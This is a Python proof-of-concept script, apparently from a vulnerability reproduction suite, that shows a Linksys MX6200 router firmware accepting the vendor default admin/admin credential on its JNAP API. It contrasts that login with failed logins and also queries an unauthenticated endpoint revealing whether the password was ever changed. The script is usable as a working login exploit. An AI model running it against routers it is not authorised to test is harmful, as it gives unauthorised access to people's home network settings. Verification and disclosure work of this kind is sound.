#!/usr/bin/env python3
# Protocol: last stdout line is "REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>" printed by _common.finish().
"""VULN-default-admin-creds - vendor default admin credential admin/admin on
Linksys MX6200 1.0.14.216738.

The vendor /etc/system_defaults ships the fixed admin credential:
    $http_admin_user=admin
    $http_admin_password=$5$jLtbrs217qUHX1kp$/...   (crypt of "admin")
    $http_admin_is_default=1
    $device::admin_password=admin
    $user_set_admin_password=false

The JNAP API accepts that default credential for every auth-protected action.
The PoC shows the contrast: no credential -> _ErrorUnauthorized, a wrong
password -> _ErrorUnauthorized, admin/admin -> OK with device settings, and the
unauthenticated IsAdminPasswordSetByUser reports false (never changed).
"""
import argparse
import sys

from _common import Checks, finish, jnap, nonce, parse_target

ACTION = "nodes/setup/GetSimpleWiFiSettings"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port (80 port)")
    args = ap.parse_args()
    scheme, host, port = parse_target(args.target, "http")
    print(f"target={args.target} host={host} http={port} nonce={nonce()}")

    checks = Checks()

    st, j, _ = jnap(host, port, ACTION, {}, creds=None)
    checks.add("control: no credentials -> _ErrorUnauthorized",
               (j or {}).get("result") == "_ErrorUnauthorized",
               f"result={(j or {}).get('result')}")

    st, j, _ = jnap(host, port, ACTION, {}, creds="admin:wrong-default-check")
    checks.add("control: wrong password -> _ErrorUnauthorized",
               (j or {}).get("result") == "_ErrorUnauthorized",
               f"result={(j or {}).get('result')}")

    st, j, txt = jnap(host, port, ACTION, {}, creds="admin:admin")
    out = (j or {}).get("output") or {}
    settings = out.get("simpleWiFiSettings")
    checks.add("trigger: default credential admin/admin -> OK with settings",
               (j or {}).get("result") == "OK" and isinstance(settings, list),
               f"result={(j or {}).get('result')} bands={len(settings or [])}")

    st, j, _ = jnap(host, port, "nodes/setup/IsAdminPasswordSetByUser", {})
    by_user = ((j or {}).get("output") or {}).get("isAdminPasswordSetByUser")
    checks.add("unauthenticated IsAdminPasswordSetByUser reports false (default password in use)",
               (j or {}).get("result") == "OK" and by_user is False,
               f"isAdminPasswordSetByUser={by_user}")

    if checks.all_ok:
        finish("PASS",
               "JNAP accepted shipped default credential admin/admin (GetSimpleWiFiSettings OK) "
               "while no/wrong credentials returned _ErrorUnauthorized; "
               "IsAdminPasswordSetByUser=false")
    finish("FAIL", "failed: " + ",".join(i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        sys.exit(main() or 0)
    except SystemExit:
        raise
    except Exception as e:  # noqa: BLE001
        finish("FAIL", f"PoC exception: {type(e).__name__}: {e}")
